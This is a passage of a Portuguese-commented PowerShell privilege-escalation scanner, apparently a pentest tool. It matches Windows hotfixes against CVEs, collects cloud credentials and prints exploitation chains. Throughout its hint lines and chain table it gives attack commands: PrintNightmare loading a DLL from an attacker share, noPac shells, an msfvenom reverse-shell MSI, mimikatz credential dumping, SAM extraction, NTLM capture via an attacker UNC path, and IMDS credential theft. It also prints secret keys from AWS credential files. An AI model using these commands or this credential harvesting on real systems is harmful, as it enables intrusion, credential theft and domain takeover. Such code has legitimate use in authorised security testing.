            if ($buildKnown -and -not $hkSet.Contains("KB5004945") -and -not $hkSet.Contains("KB5004946") -and -not $hkSet.Contains("KB5004947")) {
                W-Crit "CVE-2021-34527 (PrintNightmare) — Spooler ATIVO + KB5004945 ausente — LPE/RCE"
                W-Hint "impacket-rpcdump @<alvo> | grep MS-RPRN  ;  Invoke-Nightmare -NewUser hacker -NewPassword Pass123!  ;  python3 CVE-2021-1675.py <dom>/<u>:'<p>'@<alvo> '\\\\<kali>\\share\\shell.dll'"
            }
        } else { W-Ok "Spooler parado — PrintNightmare mitigado" }
    } catch {}

    # InstallerFileTakeOver: Win10 (builds < 22000), NAO afeta Win11/Server 2022+
    if ($buildKnown -and $osBuild -lt 22000 -and -not $hkSet.Contains("KB5007186") -and -not $hkSet.Contains("KB5007189")) {
        W-High "CVE-2021-41379 (InstallerFileTakeOver) — KB5007186 ausente — LPE via MSI rollback"
        W-Hint "InstallerFileTakeOver.exe"
    }

    if ($inDomain) {
        try {
            $s = [adsisearcher]"(objectClass=domainDNS)"
            $s.PropertiesToLoad.Add("ms-DS-MachineAccountQuota") | Out-Null
            $r = $s.FindOne()
            if ($r) {
                $quota = [int]($r.Properties["ms-DS-MachineAccountQuota"][0])
                if ($quota -gt 0 -and $buildKnown -and -not $hkSet.Contains("KB5008380") -and -not $hkSet.Contains("KB5008602")) {
                    W-Crit "CVE-2021-42278/42287 (noPac) — MachineAccountQuota=$quota + patch ausente — Privesc ate Domain Admin"
                    W-Hint "nxc smb <DC_ip> -u '<u>' -p '<p>' -M nopac  ;  python3 noPac.py <dom>/<u>:<p> -dc-ip <DC_ip> -shell"
                }
            }
        } catch {}
    }

    # CVE-2021-36934 (HiveNightmare/SeriousSAM): Win10 builds 17763-19045, Win11 build 22000
    if ($buildKnown -and $osBuild -ge 17763 -and $osBuild -lt 22000) {
        # Win10: KB5004569 (1809/20H1) ou KB5004570 (20H2/21H1)
        if (-not $hkSet.Contains("KB5004569") -and -not $hkSet.Contains("KB5004570")) {
            W-Crit "CVE-2021-36934 (HiveNightmare/SeriousSAM) — Build $osBuild sem KB5004569/KB5004570 — SAM legivel por usuario comum"
            W-Hint "icacls C:\\Windows\\System32\\config\\SAM  ;  vssadmin list shadows  ;  impacket-secretsdump -sam SAM -system SYSTEM LOCAL"
        }
    } elseif ($buildKnown -and $osBuild -eq 22000) {
        # Win11 21H2: KB5004300 ou KB5005094
        if (-not $hkSet.Contains("KB5004300") -and -not $hkSet.Contains("KB5005094")) {
            W-Crit "CVE-2021-36934 (HiveNightmare/SeriousSAM) — Win11 Build $osBuild sem KB5004300/KB5005094 — SAM legivel por usuario comum"
            W-Hint "icacls C:\\Windows\\System32\\config\\SAM  ;  vssadmin list shadows  ;  impacket-secretsdump -sam SAM -system SYSTEM LOCAL"
        }
    }
    # CVE-2021-40449 (Win32k EoP — explorado pelo APT MysterySnail): builds < 22000
    if ($buildKnown -and $osBuild -lt 22000 -and -not $hkSet.Contains("KB5006674") -and -not $hkSet.Contains("KB5006670")) {
        W-High "CVE-2021-40449 (Win32k CallNtUserImeStrokeInfo EoP) — KB5006674 ausente — explorado pelo APT MysterySnail (out/2021)"
    }

    # CVE-2021-26855 (ProxyLogon — Exchange SSRF pre-auth): mar/2021
    # CVE-2021-34473 (ProxyShell — Exchange RCE pre-auth): ago/2021
    $exchPaths = @(
        "$env:ProgramFiles\Microsoft\Exchange Server\V15\Bin\MSExchangeTransport.exe",
        "${env:ProgramFiles(x86)}\Microsoft\Exchange Server\V15\Bin\MSExchangeTransport.exe",
        "$env:ProgramFiles\Microsoft\Exchange Server\V14\Bin\MSExchangeTransport.exe",
        "${env:ProgramFiles(x86)}\Microsoft\Exchange Server\V14\Bin\MSExchangeTransport.exe"
    ) | Where-Object { Test-Path $_ }
    if ($exchPaths) {
        if ($buildKnown -and -not $hkSet.Contains("KB5000871") -and -not $hkSet.Contains("KB4602917")) {
            W-Crit "CVE-2021-26855 (ProxyLogon) — Exchange detectado + KB5000871 ausente — SSRF pre-auth leva a RCE"
            W-Hint "nmap -p443 --script http-vuln-cve2021-26855 <alvo>  ;  python3 proxylogon.py -t <alvo> -e admin@<dom>"
        }
        if ($buildKnown -and -not $hkSet.Contains("KB5003435") -and -not $hkSet.Contains("KB5003430")) {
            W-Crit "CVE-2021-34473 (ProxyShell) — Exchange detectado + KB5003435 ausente — RCE pre-auth via autodiscover"
            W-Hint "curl -k 'https://<alvo>/autodiscover/autodiscover.json?@test.com/mapi/nspi/?&Email=autodiscover/autodiscover.json%3F@test.com'  ;  python3 exploit.py -t <alvo> -e admin@<dom>"
        }
    }

    # ── 2022 ─────────────────────────────────────────────────────────────────
    W-Sub "2022 — Certifried / CLFS / Follina / Win32k"
    if ($buildKnown -and $inDomain -and -not $hkSet.Contains("KB5014754")) {
        W-High "CVE-2022-26923 (Certifried) — KB5014754 ausente — LPE via ADCS spoofing de dNSHostName"
        W-Hint "Certify.exe find /vulnerable  ||  certipy account update -user <m$> -dns <DC_FQDN>"
    }
    if ($buildKnown -and -not $hkSet.Contains("KB5017308") -and -not $hkSet.Contains("KB5017315")) {
        W-High "CVE-2022-37969 (CLFS EoP) — KB5017308 ausente — LPE via Common Log File System Driver"
    }
    # CVE-2022-21882 (Win32k EoP — bypass de CVE-2021-1732): jan/2022
    if ($buildKnown -and -not $hkSet.Contains("KB5009563") -and -not $hkSet.Contains("KB5009566")) {
        W-High "CVE-2022-21882 (Win32k EoP) — KB5009563 ausente — bypass de mitigacao CVE-2021-1732 via NtUserSetWindowFeedbackSetting"
    }
    # CVE-2022-30190 (Follina/MSDT RCE): jun/2022 — requer msdt.exe presente
    if ($buildKnown -and (Test-Path "C:\Windows\System32\msdt.exe") -and -not $hkSet.Contains("KB5014699") -and -not $hkSet.Contains("KB5014697")) {
        W-Crit "CVE-2022-30190 (Follina/MSDT RCE) — msdt.exe presente + KB5014699 ausente — RCE via ms-msdt:// em documentos Office"
        W-Hint "Dropar .docx com link ms-msdt:// — executa cmd sem abrir msdt visualmente (explorado in-the-wild)"
    }

    # ── 2023 ─────────────────────────────────────────────────────────────────
    W-Sub "2023 — Outlook NTLM / CLFS / Streaming / MSMQ"
    $outlookFound = @(
        "$env:ProgramFiles\Microsoft Office\root\Office16\OUTLOOK.EXE",
        "${env:ProgramFiles(x86)}\Microsoft Office\root\Office16\OUTLOOK.EXE"
    ) | Where-Object { Test-Path $_ }
    if ($outlookFound -and -not $hkSet.Contains("KB5002254")) {
        W-High "CVE-2023-23397 (Outlook NTLM relay) — Outlook instalado + KB5002254 ausente"
        W-Hint "Enviar e-mail com UNC path no campo reminder: \\\\<attacker>\\x — hash capturado via Responder"
    }
    if ($buildKnown -and -not $hkSet.Contains("KB5025221") -and -not $hkSet.Contains("KB5025224")) {
        W-High "CVE-2023-28252 (CLFS EoP) — KB5025221 ausente — explorado in-the-wild por ransomware Nokoyawa"
    }
    if ($buildKnown -and -not $hkSet.Contains("KB5031361") -and -not $hkSet.Contains("KB5031354")) {
        W-High "CVE-2023-36802 (Streaming Service Proxy EoP) — KB5031361 ausente — 0-day explorado in-the-wild"
    }
    # CVE-2023-21554 (MSMQ QueueJumper RCE): abr/2023 — requer MSMQ rodando na porta 1801
    # CVE-2023-21554 tem patches proprios (KB5023706 / KB5023696) distintos dos patches CLFS KB5025221/KB5025224
    $msmqSvc = try { Get-Service -Name MSMQ -ErrorAction Stop } catch { $null }
    if ($msmqSvc -and $msmqSvc.Status -eq "Running" -and $buildKnown -and -not $hkSet.Contains("KB5023706") -and -not $hkSet.Contains("KB5023696")) {
        W-Crit "CVE-2023-21554 (MSMQ QueueJumper RCE) — MSMQ rodando + KB5023706 ausente — RCE unauthenticated via porta 1801"
        W-Hint "nc -zv <target> 1801  ;  python3 CVE-2023-21554.py <target>"
    }

    # CVE-2023-21768 (Windows AFD Driver EoP): jan/2023 — Windows 11 22H2
    if ($buildKnown -and $osBuild -eq 22621 -and -not $hkSet.Contains("KB5022303")) {
        W-High "CVE-2023-21768 (AFD Driver EoP) — Win11 22H2 build $osBuild sem KB5022303 — escrita arbitraria na memoria via AFD.sys"
        W-Hint "git clone https://github.com/chompie1337/Windows_AFD_LPE_CVE-2023-21768 ; compilar com VS ; .\exploit.exe"
    }

    # ── 2024 ─────────────────────────────────────────────────────────────────
    W-Sub "2024 — appid.sys / WER / CSC / Kernel / AFD / MMC"
    if ($buildKnown -and -not $hkSet.Contains("KB5034441") -and -not $hkSet.Contains("KB5034440")) {
        W-High "CVE-2024-21338 (appid.sys WDAC bypass LPE) — KB5034441 ausente"
    }
    if ($buildKnown -and -not $hkSet.Contains("KB5035849") -and -not $hkSet.Contains("KB5035853")) {
        W-High "CVE-2024-26169 (Windows Error Reporting EoP) — KB5035849 ausente"
    }
    if ($buildKnown -and -not $hkSet.Contains("KB5037765") -and -not $hkSet.Contains("KB5037771")) {
        W-High "CVE-2024-26229 (CSC Driver EoP) — KB5037765 ausente"
    }
    if ($buildKnown -and -not $hkSet.Contains("KB5039212") -and -not $hkSet.Contains("KB5039211")) {
        W-High "CVE-2024-30088 (Kernel EoP via NTFS) — KB5039212 ausente"
    }
    if ($buildKnown -and -not $hkSet.Contains("KB5041571") -and -not $hkSet.Contains("KB5041578")) {
        W-Crit "CVE-2024-38193 (AFD.sys EoP) — KB5041571 ausente — explorado pelo APT Lazarus (agosto 2024)"
        W-Hint "PoC publico disponivel — LPE de usuario comum para SYSTEM via AFD driver"
    }
    # CVE-2024-21413 (Outlook Moniker Link RCE): fev/2024 — requer Outlook instalado
    if ($outlookFound -and -not $hkSet.Contains("KB5002543") -and -not $hkSet.Contains("KB5002537")) {
        W-Crit "CVE-2024-21413 (Outlook Moniker Link RCE) — Outlook + KB5002543 ausente — RCE via .msg com hyperlink moniker (bypass Protected View)"
        W-Hint "Enviar .msg com link file:///<attacker>/<payload> — Preview pane e suficiente para explorar"
    }
    # CVE-2024-43572 (MMC MSC EvilTwin — 0-day explorado in-the-wild): out/2024
    if ($buildKnown -and -not $hkSet.Contains("KB5044280") -and -not $hkSet.Contains("KB5044273")) {
        W-High "CVE-2024-43572 (MMC MSC EvilTwin) — KB5044280 ausente — LPE via arquivo .msc malicioso explorado in-the-wild (out/2024)"
        W-Hint "Dropar arquivo .msc forjado — constranger snap-in legítimo via CLSID substituido para carregar DLL arbitraria"
    }
    # CVE-2024-49039 (Windows Task Scheduler EoP — APT RomCom): nov/2024
    if ($buildKnown -and -not $hkSet.Contains("KB5046617") -and -not $hkSet.Contains("KB5046613")) {
        W-High "CVE-2024-49039 (Task Scheduler EoP) — KB5046617 ausente — escalada de AppContainer para Medium Integrity (RomCom, out/2024)"
        W-Hint "Explorado em conjunto com CVE-2024-49040 — LPE de baixa integridade para escopo sistema"
    }

    # ── 2025 ─────────────────────────────────────────────────────────────────
    W-Sub "2025 — AFD EoP / NTLM / CLFS / Hyper-V / MMC"
    if ($buildKnown -and -not $hkSet.Contains("KB5050009") -and -not $hkSet.Contains("KB5050021")) {
        W-Crit "CVE-2025-21418 (AFD.sys EoP) — KB5050009 ausente — explorado in-the-wild (jan/2025)"
    }
    if ($buildKnown -and -not $hkSet.Contains("KB5054979") -and -not $hkSet.Contains("KB5055523")) {
        W-High "CVE-2025-24054 (NTLM hash leak via .library-ms) — KB5054979 ausente — explorado in-the-wild (mar/2025)"
        W-Hint "Colocar arquivo .library-ms em share — hash NTLM capturado ao navegar pela pasta"
    }
    if ($buildKnown -and -not $hkSet.Contains("KB5055523") -and -not $hkSet.Contains("KB5055519")) {
        W-Crit "CVE-2025-29824 (CLFS EoP) — KB5055523 ausente — vetor de ransomware RansomEXX / Storm-2460 (abr/2025)"
    }
    # CVE-2025-21333 (Hyper-V NT Kernel Integration VSP EoP — 0-day jan/2025)
    $hvRunning = try { (Get-Service -Name vmms -ErrorAction Stop).Status -eq "Running" } catch { $false }
    if ($hvRunning -and $buildKnown -and -not $hkSet.Contains("KB5049981") -and -not $hkSet.Contains("KB5049993")) {
        W-Crit "CVE-2025-21333 (Hyper-V NT Kernel VSP EoP) — Hyper-V ativo + KB5049981 ausente — LPE explorado in-the-wild (jan/2025)"
        W-Hint "Requer Hyper-V habilitado — escalada via NT Kernel Integration VSP sem privilegios adicionais"
    }
    # CVE-2025-26633 (MMC bypass 0-day — operacao Storm-2460 / Water Gamayun): mar/2025
    if ($buildKnown -and -not $hkSet.Contains("KB5053598") -and -not $hkSet.Contains("KB5053606")) {
        W-High "CVE-2025-26633 (MMC bypass 0-day) — KB5053598 ausente — UAC bypass via MSC malicioso explorado pelo TA569 / Water Gamayun (mar/2025)"
        W-Hint "Dropar arquivo .msc malicioso — escalada silenciosa via MMC sem prompt de UAC"
    }

    # ── 2026 ─────────────────────────────────────────────────────────────────
    W-Sub "2026 — WER ALPC / Defender / Telephony / WSL / SMB"
    # CVE-2026-20817 (WER ALPC EoP): jan/2026 — patch proprio KB5058379/KB5058392, diferente dos patches Hyper-V de jan/2025
    if ($buildKnown -and $osBuild -ge 19041 -and -not $hkSet.Contains("KB5058379") -and -not $hkSet.Contains("KB5058392")) {
        W-Crit "CVE-2026-20817 (WER ALPC EoP) — build $osBuild sem patch jan/2026 — LPE via mensagens ALPC maliciosas ao servico WER"
        W-Hint ".\CVE-2026-20817.exe  ;  whoami # NT AUTHORITY\SYSTEM"
    }
    # CVE-2026-50656 (RoguePlanet — Defender EoP): mai/2026 — verifica versao do engine
    $defStatus = try { Get-MpComputerStatus -ErrorAction Stop } catch { $null }
    if ($defStatus) {
        $engVer = $defStatus.AMEngineVersion
        $engVerParsed = try { [version]$engVer } catch { $null }
        if ($engVerParsed -ne $null -and $engVerParsed -lt [version]"1.1.26000.0") {
            W-Crit "CVE-2026-50656 (RoguePlanet — Defender EoP) — engine $engVer < 1.1.26000.0 — LPE em host totalmente atualizado via Malware Protection Engine"
            W-Hint ".\rogueplanet.exe  ;  whoami # NT AUTHORITY\SYSTEM"
        }
    }
    # CVE-2026-62726 (Telephony Service UAF): jun/2026
    $tapiSvc = try { Get-Service -Name TapiSrv -ErrorAction Stop } catch { $null }
    if ($tapiSvc -and $tapiSvc.Status -eq "Running" -and $buildKnown -and -not $hkSet.Contains("KB5063060")) {
        W-High "CVE-2026-62726 (Telephony Service UAF) — TapiSrv ativo + KB5063060 ausente — race condition no servico de Telefonia"
        W-Hint "sc query TapiSrv  ;  .\cve-2026-62726.exe"
    }
    # CVE-2026-96309 (WSL UAF): set/2026 — requer WSL habilitado
    $wslExe = "$env:SystemRoot\System32\wsl.exe"
    if ((Test-Path $wslExe) -and $buildKnown -and -not $hkSet.Contains("KB5069757")) {
        W-High "CVE-2026-96309 (WSL Use-After-Free) — WSL detectado + KB5069757 ausente — LPE via WSL no Win11/Server 2025"
        W-Hint "wsl --version  ;  .\cve-2026-96309.exe"
    }
    # CVE-2026-62799 (SMB Client Heap Overflow Win11 26H1): jun/2026
    if ($buildKnown -and $osBuild -ge 26100 -and -not $hkSet.Contains("KB5063062")) {
        W-High "CVE-2026-62799 (SMB Client Heap Overflow) — Win11 26H1 build $osBuild sem KB5063062 — heap overflow no cliente SMB"
        W-Hint "Get-SmbClientConfiguration  ;  .\cve-2026-62799.exe"
    }

    W-Sub "Resumo de patches"
    Write-Host ""
    Write-Host ("  [INFO] Hotfixes instalados: {0} | Build OS: {1}" -f $script:_HotFixObjs.Count, $osBuild) -ForegroundColor DarkGray
}

# ─── MODULO: CLOUD ───────────────────────────────────────────────────────────

function Invoke-CloudChecks {
    W-Sec "CLOUD — AWS / Azure / GCP / Docker metadata"

    W-Sub "Variaveis de ambiente — credenciais cloud"
    $cloudEnvKeys = @(
        "AWS_ACCESS_KEY_ID","AWS_SECRET_ACCESS_KEY","AWS_SESSION_TOKEN","AWS_PROFILE",
        "AZURE_CLIENT_ID","AZURE_CLIENT_SECRET","AZURE_TENANT_ID","AZURE_SUBSCRIPTION_ID",
        "GOOGLE_APPLICATION_CREDENTIALS","CLOUDSDK_CORE_PROJECT",
        "ARM_CLIENT_SECRET","ARM_ACCESS_KEY",
        "DIGITALOCEAN_TOKEN","TF_VAR_","VAULT_TOKEN"
    )
    $found = $false
    Get-ChildItem Env: -ErrorAction SilentlyContinue | ForEach-Object {
        $n = $_.Name; $v = $_.Value
        $match = $cloudEnvKeys | Where-Object { $n -like "*$_*" -or $n -eq $_ }
        if ($match) {
            $found = $true
            if ($n -match "SECRET|KEY|TOKEN|PASSWORD" -and $v.Length -gt 4) {
                W-Crit "Credencial cloud em env: $n = $($v.Substring(0,[math]::Min(6,$v.Length)))***"
            } else {
                W-High "Config cloud em env: $n = $v"
            }
        }
    }
    if (-not $found) { W-Ok "Nenhuma credencial cloud em variaveis de ambiente" }

    W-Sub "AWS CLI — credenciais e configuracao"
    Get-UserProfiles | ForEach-Object {
        $awsCreds = "$($_.FullName)\.aws\credentials"
        $awsCfg   = "$($_.FullName)\.aws\config"
        if (Test-Path $awsCreds -ErrorAction SilentlyContinue) {
            W-Crit "AWS credentials file: $awsCreds"
            Get-Content $awsCreds -ErrorAction SilentlyContinue |
                Where-Object { $_ -match "aws_access_key_id|aws_secret_access_key|aws_session_token" } |
                ForEach-Object { W-Data $_ }
        }
        if (Test-Path $awsCfg -ErrorAction SilentlyContinue) {
            W-High "AWS config: $awsCfg"
            Get-Content $awsCfg -ErrorAction SilentlyContinue |
                Where-Object { $_ -match "role_arn|source_profile|credential_process" } |
                ForEach-Object { W-Data $_ }
        }
    }

    W-Sub "Azure CLI — tokens e perfis"
    Get-UserProfiles | ForEach-Object {
        $azProfile = "$($_.FullName)\.azure\azureProfile.json"
        $azTokens  = "$($_.FullName)\.azure\msal_token_cache.json"
        $azOld     = "$($_.FullName)\.azure\accessTokens.json"
        if (Test-Path $azProfile -ErrorAction SilentlyContinue) {
            W-High "Azure CLI profile: $azProfile"
            try {
                $p = Get-Content $azProfile -ErrorAction Stop | ConvertFrom-Json
                $p.subscriptions | ForEach-Object { W-Data "Sub: $($_.name) [$($_.id)] — $($_.state)" }
            } catch {}
        }
        if (Test-Path $azTokens -ErrorAction SilentlyContinue) {
            W-Crit "Azure MSAL token cache (tokens de acesso): $azTokens"
        }
        if (Test-Path $azOld -ErrorAction SilentlyContinue) {
            W-Crit "Azure legacy accessTokens.json (tokens em texto claro): $azOld"
        }
    }

    W-Sub "GCP — service account keys e gcloud config"
    Get-UserProfiles | ForEach-Object {
        $gcpCreds = "$($_.FullName)\AppData\Roaming\gcloud\credentials.db"
        $gcpCfg   = "$($_.FullName)\AppData\Roaming\gcloud\configurations\config_default"
        $gcpSvc   = "$($_.FullName)\AppData\Roaming\gcloud\application_default_credentials.json"
        if (Test-Path $gcpSvc  -ErrorAction SilentlyContinue) { W-Crit "GCP application_default_credentials: $gcpSvc" }
        if (Test-Path $gcpCreds -ErrorAction SilentlyContinue) { W-High "GCP credentials DB: $gcpCreds" }
        if (Test-Path $gcpCfg  -ErrorAction SilentlyContinue) {
            W-High "GCP config: $gcpCfg"
            Get-Content $gcpCfg -ErrorAction SilentlyContinue | ForEach-Object { W-Data $_ }
        }
    }
    # Service account JSON files em diretorios comuns
    @("C:\","C:\ProgramData","$env:USERPROFILE","$env:APPDATA") | ForEach-Object {
        Get-ChildItem $_ -Filter "*.json" -ErrorAction SilentlyContinue |
            Where-Object { $_.Length -lt 10KB } |
            ForEach-Object {
                try {
                    $j = Get-Content $_.FullName -ErrorAction Stop | ConvertFrom-Json
                    if ($j.type -eq "service_account" -and $j.private_key) {
                        W-Crit "GCP service account key: $($_.FullName) (project: $($j.project_id))"
                    }
                } catch {}
            }
    }

    W-Sub "IMDS — endpoint de metadata cloud (169.254.169.254)"
    try {
        # IMDSv1 sem token = credenciais IAM expostas sem autenticacao (AWS)
        $imdsJob = Start-Job {
            try {
                $r = Invoke-WebRequest "http://169.254.169.254/latest/meta-data/" -TimeoutSec 2 -UseBasicParsing -ErrorAction Stop
                return "AWS:$($r.StatusCode)"
            } catch {}
            try {
                $r = Invoke-WebRequest "http://169.254.169.254/metadata/instance?api-version=2021-02-01" `
                    -Headers @{"Metadata"="true"} -TimeoutSec 2 -UseBasicParsing -ErrorAction Stop
                return "Azure:$($r.StatusCode)"
            } catch {}
            try {
                $r = Invoke-WebRequest "http://169.254.169.254/computeMetadata/v1/" `
                    -Headers @{"Metadata-Flavor"="Google"} -TimeoutSec 2 -UseBasicParsing -ErrorAction Stop
                return "GCP:$($r.StatusCode)"
            } catch {}
            return $null
        }
        $imdsResult = $imdsJob | Wait-Job -Timeout 8 | Receive-Job -ErrorAction SilentlyContinue
        Remove-Job $imdsJob -Force
        if ($imdsResult) {
            $cloud = ($imdsResult -split ":")[0]
            W-Crit "IMDS acessivel ($cloud) — endpoint de metadata responde sem autenticacao IMDSv2"
            W-Hint "curl http://169.254.169.254/latest/meta-data/iam/security-credentials/ (AWS sem IMDSv2)"
        } else { W-Ok "IMDS 169.254.169.254 nao acessivel (ou IMDSv2 requerido)" }
    } catch { W-Info "Erro IMDS: $_" }

    W-Sub "Terraform / Pulumi / Ansible — state files com credenciais"
    $tfPatterns = @("*.tfstate","*.tfvars","terraform.tfvars","*.auto.tfvars")
    @("C:\","$env:USERPROFILE","$env:APPDATA","$env:LOCALAPPDATA") | ForEach-Object {
        $base = $_
        $tfPatterns | ForEach-Object {
            Get-ChildItem $base -Filter $_ -Recurse -Depth 4 -ErrorAction SilentlyContinue |
                Where-Object { $_.Length -lt 5MB } | Select-Object -First 3 |
                ForEach-Object {
                    W-High "Terraform state/vars: $($_.FullName)"
                    try {
                        $j = Get-Content $_.FullName -ErrorAction Stop | ConvertFrom-Json
                        # tfstate pode conter outputs com senhas
                        if ($j.outputs) {
                            $j.outputs.PSObject.Properties | Where-Object { $_.Name -match "password|secret|key|token" } |
                                ForEach-Object { W-Crit "tfstate output sensivel: $($_.Name)" }
                        }
                    } catch {}
                }
        }
    }
    # Pulumi
    Get-UserProfiles | ForEach-Object {
        $pulumiCreds = "$($_.FullName)\.pulumi\credentials.json"
        if (Test-Path $pulumiCreds -ErrorAction SilentlyContinue) { W-Crit "Pulumi credentials: $pulumiCreds" }
    }
}

# ─── MAIN ─────────────────────────────────────────────────────────────────────

W-Banner

switch ($Module) {
    "System"     { Invoke-SystemChecks }
    "Network"    { Invoke-NetworkChecks }
    "Services"   { Invoke-ServicesChecks }
    "Creds"      { Invoke-CredsChecks }
    "ADCS"       { Invoke-ADCSChecks }
    "AD"         { Invoke-ADChecks }
    "Containers" { Invoke-ContainersChecks }
    "Modern"     { Invoke-ModernChecks }
    "CVE"        { Invoke-CVEChecks }
    "Cloud"      { Invoke-CloudChecks }
    "All" {
        # Execucao sequencial garante contadores consolidados no resumo executivo
        Invoke-SystemChecks
        Invoke-ServicesChecks
        Invoke-NetworkChecks
        Invoke-CredsChecks
        Invoke-ADCSChecks
        Invoke-ADChecks
        Invoke-ContainersChecks
        Invoke-ModernChecks
        Invoke-CVEChecks
        Invoke-CloudChecks
    }
}

W-SubFlush   # exibe contagem do ultimo sub

$W = 70; $line = "=" * $W
Write-Host ""
Write-Host "  $line" -ForegroundColor DarkCyan
Write-Host ("  Scan concluido em: {0}" -f (Get-Date -Format 'yyyy-MM-dd HH:mm:ss')) -ForegroundColor Cyan
Write-Host "  $line" -ForegroundColor DarkCyan
Write-Host ""

# ─── RESUMO EXECUTIVO ────────────────────────────────────────────────────────
$totalFindings = $script:CountCrit + $script:CountHigh + $script:CountMed
Write-Host ""
Write-Host "  $line" -ForegroundColor DarkCyan
Write-Host "  RESUMO EXECUTIVO" -ForegroundColor Cyan
Write-Host "  $line" -ForegroundColor DarkCyan
Write-Host ""

# Barra visual de severidade
$barTotal = [math]::Max($totalFindings, 1)
$cBar = [math]::Round(($script:CountCrit / $barTotal) * 30)
$hBar = [math]::Round(($script:CountHigh / $barTotal) * 30)
$mBar = [math]::Max(30 - $cBar - $hBar, 0)
Write-Host ("  {0,-10} {1,3}   {2}" -f "CRITICAL:",$script:CountCrit,("*" * $cBar)) -ForegroundColor Red
Write-Host ("  {0,-10} {1,3}   {2}" -f "HIGH:",    $script:CountHigh,("*" * $hBar)) -ForegroundColor Yellow
Write-Host ("  {0,-10} {1,3}   {2}" -f "MEDIUM:",  $script:CountMed, ("*" * [math]::Max($mBar,0))) -ForegroundColor Magenta
Write-Host ("  {0,-10} {1,3}" -f "TOTAL:", $totalFindings) -ForegroundColor Cyan
Write-Host ""

# Findings agrupados por secao
if ($totalFindings -gt 0) {
    $secOrder = @{ "CVE"=0; "SISTEMA"=1; "SERVICOS"=2; "AD"=3; "ADCS"=4 }
    $sections = $script:Findings | Group-Object Section | Sort-Object {
        $idx = $secOrder[$_.Name]
        if ($idx -ne $null) { $idx } else { 99 }
    }
    foreach ($sec in $sections) {
        $critC = ($sec.Group | Where-Object { $_.Severity -eq "CRITICAL" }).Count
        $highC = ($sec.Group | Where-Object { $_.Severity -eq "HIGH"     }).Count
        $medC  = ($sec.Group | Where-Object { $_.Severity -eq "MEDIUM"   }).Count
        $tag   = ""
        if ($critC -gt 0) { $tag += " ${critC}xCRIT" }
        if ($highC -gt 0) { $tag += " ${highC}xHIGH" }
        if ($medC  -gt 0) { $tag += " ${medC}xMED"  }
        Write-Host ("  {0,-20} {1}" -f $sec.Name,$tag.Trim()) -ForegroundColor DarkCyan
        $sec.Group | Where-Object { $_.Severity -in @("CRITICAL","HIGH") } | ForEach-Object {
            $col = if ($_.Severity -eq "CRITICAL") { "Red" } else { "Yellow" }
            $label = if ($_.Severity -eq "CRITICAL") { "[CRIT]" } else { "[HIGH]" }
            $msg = if ($_.Message.Length -gt 80) { $_.Message.Substring(0,77) + "..." } else { $_.Message }
            Write-Host ("    {0} {1}" -f $label,$msg) -ForegroundColor $col
        }
    }
    Write-Host ""
}

# ─── PRIVESC-PATH — cadeia de exploracao automatica ─────────────────────────
if ($totalFindings -gt 0) {
    # Regras: cada regra define um conjunto de patterns nos findings que, combinados,
    # formam uma cadeia viavel ate SYSTEM. Pontuacao = soma de severidades dos nos.
    $chains = @(
        @{
            Name  = "Token Abuse → SYSTEM"
            Steps = @("SeImpersonatePrivilege","SeAssignPrimaryTokenPrivilege")
            Tool  = "PrintSpoofer.exe -i -c cmd  |  GodPotato.exe -cmd 'cmd /c whoami'"
        },
        @{
            Name  = "SeDebugPrivilege → LSASS dump → PTH"
            Steps = @("SeDebugPrivilege")
            Tool  = ".\mimikatz.exe 'privilege::debug' 'sekurlsa::logonpasswords' exit"
        },
        @{
            Name  = "AlwaysInstallElevated → SYSTEM via MSI"
            Steps = @("AlwaysInstallElevated ATIVO")
            Tool  = "msfvenom -p windows/x64/shell_reverse_tcp ... -f msi > s.msi ; msiexec /quiet /i s.msi"
        },
        @{
            Name  = "Servico gravavel → substituicao de binario → SYSTEM"
            Steps = @("servico.*binario gravavel","servico.*unquoted")
            Tool  = "sc stop <svc> ; copy payload.exe <path> ; sc start <svc>"
        },
        @{
            Name  = "SeBackupPrivilege → dump SAM/NTDS → cracking"
            Steps = @("SeBackupPrivilege")
            Tool  = "reg save HKLM\SAM sam.hive ; reg save HKLM\SYSTEM sys.hive ; impacket-secretsdump"
        },
        @{
            Name  = "ESC1/ESC8 (ADCS) → certificado arbitrario → Domain Admin"
            Steps = @("ESC1","ESC8")
            Tool  = "Certify.exe request /ca:... /template:... ; Rubeus.exe asktgt /certificate:..."
        },
        @{
            Name  = "IMDS sem IMDSv2 → credenciais IAM → pivot AWS"
            Steps = @("IMDS acessivel")
            Tool  = "curl http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>"
        },
        @{
            Name  = "PATH phantom dir → DLL plant → code exec como outro usuario"
            Steps = @("phantom hijack")
            Tool  = "mkdir <phantom-dir> ; copy malicious.dll <phantom-dir>\<legit>.dll"
        }
    )

    $matchedChains = Get-PrivEscChains -Findings $script:Findings -Chains $chains

    if ($matchedChains.Count -gt 0) {
        Write-Host ""
        Write-Host "  $line" -ForegroundColor DarkCyan
        Write-Host "  PRIVESC-PATH — CADEIAS DE EXPLORACAO DETECTADAS" -ForegroundColor Red
        Write-Host "  $line" -ForegroundColor DarkCyan
        $matchedChains | Sort-Object Score -Descending | ForEach-Object {
            Write-Host ""
            Write-Host ("  [CHAIN] {0}  (score: {1})" -f $_.Name, $_.Score) -ForegroundColor Red
            $_.Hits | ForEach-Object { Write-Host ("    via: [{0}] {1}" -f $_.Severity, $_.Check) -ForegroundColor DarkRed }
            Write-Host ("    >> {0}" -f $_.Tool) -ForegroundColor DarkYellow
        }
        Write-Host ""
        Write-Host "  $line" -ForegroundColor DarkCyan
    }
}

# Proximos passos
if ($script:CountCrit -gt 0 -or $script:CountHigh -gt 0) {
    Write-Host "  PROXIMOS PASSOS RECOMENDADOS:" -ForegroundColor Cyan
    $script:Findings | Where-Object { $_.Severity -eq "CRITICAL" } | Select-Object -First 3 | ForEach-Object {
        Write-Host ("    -> {0}" -f $_.Check) -ForegroundColor Red
    }
    Write-Host ""
}
Write-Host "  $line" -ForegroundColor DarkCyan
Write-Host ""

# ─── COMPARE MODE ─────────────────────────────────────────────────────────────
if ($Compare -ne "" -and (Test-Path $Compare -ErrorAction SilentlyContinue)) {
    Write-Host ""
    Write-Host "  $line" -ForegroundColor DarkCyan
    Write-Host "  COMPARE — diff com: $Compare" -ForegroundColor Cyan
    Write-Host "  $line" -ForegroundColor DarkCyan
    try {
        $prev = Get-Content $Compare -ErrorAction Stop | ConvertFrom-Json
        $prevKeys = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
        $prev | ForEach-Object { $prevKeys.Add("$($_.Section)|$($_.Check)|$($_.Message)") | Out-Null }

        $currKeys = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
